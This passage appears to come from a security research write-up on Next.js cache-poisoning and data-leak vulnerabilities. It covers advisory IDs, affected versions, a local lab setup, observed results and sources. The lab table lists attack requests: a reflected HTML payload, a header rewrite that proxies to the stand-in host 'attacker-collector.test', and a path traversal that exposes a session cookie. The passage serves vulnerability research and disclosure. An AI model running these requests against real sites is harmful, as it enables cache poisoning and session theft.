| GHSA-4jqv-mc3x-m676 | CVE-2026-94543 | Pages | 15.0.0–15.5.26, 16.0.0–16.3.7 → 15.5.27 / 16.3.8 | CP (SSG/ISR) |
| GHSA-3w37-wq28-93x7 | CVE-2026-94544 | App | 16.3.0–16.3.7 → 16.3.8 | `use cache` Draft Mode leak |
| GHSA-rhh4-g77r-r9qj | CVE-2026-119349 | App | 16.0.0–16.4.4 → 16.4.5 | `use cache` cross-user |
| GHSA-vvgp-ww4w-46vf | CVE-2026-119350 | App | 16.4.0–16.4.4 → 16.4.5 | CP (fallback shell, persistent 404) |
| GHSA-pc58-hwjq-p385 | CVE-2026-119348 | App | ≤15.5.28, 16.0.0–16.4.4 → 15.5.29 / 16.4.5 | response desync behind HTTP/1.1 proxy |
| GHSA-f3mh-rxg3-f5g2 | CVE-2026-119346 | both (Edge) | 15.0.0–15.5.28, 16.0.0–16.4.4 → 15.5.29 / 16.4.5 | HttpOnly cookie in response header |

Full list: `gh api /repos/vercel/next.js/security-advisories`, or https://github.com/vercel/next.js/security/advisories

---

## 5. Lab evidence (how the [lab] claims were produced)

**Setup**

- Scratch apps were built with `npm install next@<v> react@19.2 react-dom@19.2` and `next build && next start -H 127.0.0.1`.
- Node v26.10.0. No proxy in front. Nothing from the lab is committed.
- Versions: 16.2.4, 16.2.10, 16.5.0 (App Router) and 14.2.9, 14.2.10 (Pages Router).

**Routes**

| Route | Type | Purpose |
|---|---|---|
| `/` | static | stage-2 target for P1 |
| `/static-page` | static | |
| `/isr` | `revalidate = 60` | |
| `/dyn` | renders `searchParams.q` | reflection |
| `/account` | renders the `session` cookie | the secret |
| `/settings/[[...tab]]` | renders the `session` cookie | P3 |
| `/mirror` | dynamic | behind `proxy.js` returning `NextResponse.next({ headers: request.headers })` |
| `/landing` | `has` header rewrite | P2 |

**Observed results**

| Request | 16.2.4 | 16.2.10 | 16.5.0 |
|---|---|---|---|
| `GET /dyn?q=<img…>` + `RSC: 1`, no `_rsc` | 200 `text/x-component`, `__PAGE__?{"q":"<img…>"}` | 200 RSC, `__PAGE__?{"q":"<b>"}` | **307** → `?…&_rsc` |
| same + `_rsc=` (empty) | 200 RSC | – | 200 RSC, `<img src=x>` raw in rendered children |
| `GET /dyn` + `RSC: 0` | **200 `text/x-component`** (CVE-2026-44576) | 200 HTML | 200 HTML |
| `GET /dyn.rsc` | 404 | – | 404 |
| `/mirror` + `Content-Type: text/html`, `Refresh`, `X-Foo`, `Cache-Control`, `X-Accel-Expires`, `Surrogate-Control` | all mirrored | – | all mirrored, also on static `/` |
| `/landing` + `x-tenant: attacker-collector.test/#` | proxies to `attacker-collector.test` | proxies to `attacker-collector.test` | encoded → `Invalid URL` |
| `/settings/x.css` (cookie) | 200 HTML with secret, `private, no-store` | – | same |
| `/_next/static/%2e%2e/%2e%2e/account` (`curl --path-as-is`) | 200 with secret | – | 200 with secret (but a browser normalizes this first) |
| `/account;x.css`, `%2F`, `%3B`, `%3F`, `%23`, `%00`, `%0A`, `/account/x.css`, `..%2F` | 404 | – | 404 |

---

## 6. Open questions / not verified

1. No nginx or Varnish container was run. All "proxy caches X" steps are from nginx/Varnish docs and source.
   - The P1 claim that nginx honours a mirrored **`X-Accel-Expires`** on a response that also carries Next's `Vary` is untested.
   - So is the claim that `proxy_ignore_headers Vary` is then enough.
2. P2: that Next's external-rewrite proxy passes the upstream `Cache-Control: public, s-maxage=…` through unchanged was not observed, because port 80 could not be bound locally. It is expected from http-proxy's passthrough behaviour [unverified].
3. P1 on Chrome: that headless Chrome follows a `Refresh: 0; url=…` **response header** is assumed (zhero relies on it), not tested here.
4. CVE-2025-49005 on 15.3.2 was not run. The claim rests on the `setVaryHeader` source diff and the Vercel changelog.
5. The zhero Re:CACHE article does not show the target's middleware. That the header mirroring there was app-level `NextResponse.next({ headers })` misuse is my inference, consistent with my lab and with CVE-2025-57822's precondition.
6. Advisory texts for CVE-2026-94484/94543 and the `use cache` advisories give no reproduction detail.
7. `node:24.23.0-alpine` is the newest Node 24 Alpine tag seen on Docker Hub. I did not check whether Next 16.5.0 builds on it; the lab ran on Node 26.10. `next@16.5.0` declares `engines.node: ">=20.9.0"` [checked in the installed package.json].

---

## Sources

- Next.js docs, *Using a CDN with Next.js* (lastUpdated 2026-08-25): https://nextjs.org/docs/app/guides/cdn-caching
- Next.js source (tags v15.3.2, v15.3.3, v15.5.29, v16.2.4, v16.3.0, v16.5.0):
  - `packages/next/src/server/base-server.ts`
  - `packages/next/src/server/config-shared.ts`
  - `packages/next/src/shared/lib/router/utils/cache-busting-search-param.ts`
  - `packages/next/src/client/components/app-router-headers.ts`
  - Browse at https://github.com/vercel/next.js/tree/v16.5.0/packages/next/src
- Fix commits:
  - `3e247110b3` (CVE-2026-44576), `8c96fec056` (CVE-2026-44582), `ac51823b5b` (CVE-2026-44572), `25926510f8` (CVE-2026-44575), `d3033266c6` (CVE-2026-64645)
  - https://github.com/vercel/next.js/commit/<sha>
- GitHub Security Advisories: https://github.com/vercel/next.js/security/advisories (IDs in Section 4)
- Vercel changelogs:
  - https://vercel.com/changelog/cve-2025-49005
  - https://vercel.com/changelog/cve-2025-49826
  - https://vercel.com/changelog/cve-2025-32421
  - https://vercel.com/changelog/cve-2025-57752
- Issue #79346: https://github.com/vercel/next.js/issues/79346
- zhero (Allam Rachid) and inzo_ (Allam Yasser):
  - https://zhero-web-sec.github.io/research-and-things/re-cache-excessive-reflection-type-confusion-and-0-click-sxss-on-nextjs
  - https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
  - https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- PortSwigger, *Gotta cache 'em all* (Martin Doyhenard): https://portswigger.net/research/gotta-cache-em-all
- nginx proxy module docs: https://nginx.org/en/docs/http/ngx_http_proxy_module.html
- nginx source, `ngx_http_upstream_process_cache_control`: https://github.com/nginx/nginx/blob/master/src/http/ngx_http_upstream.c
- Varnish builtin VCL: https://github.com/varnishcache/varnish-cache/blob/master/bin/varnishd/builtin.vcl
- Docker Hub tags checked 2026-12-06: `nginx:1.30.8-alpine` (stable branch; nginx.org lists mainline 1.31.10), `node:24.23.0-alpine`
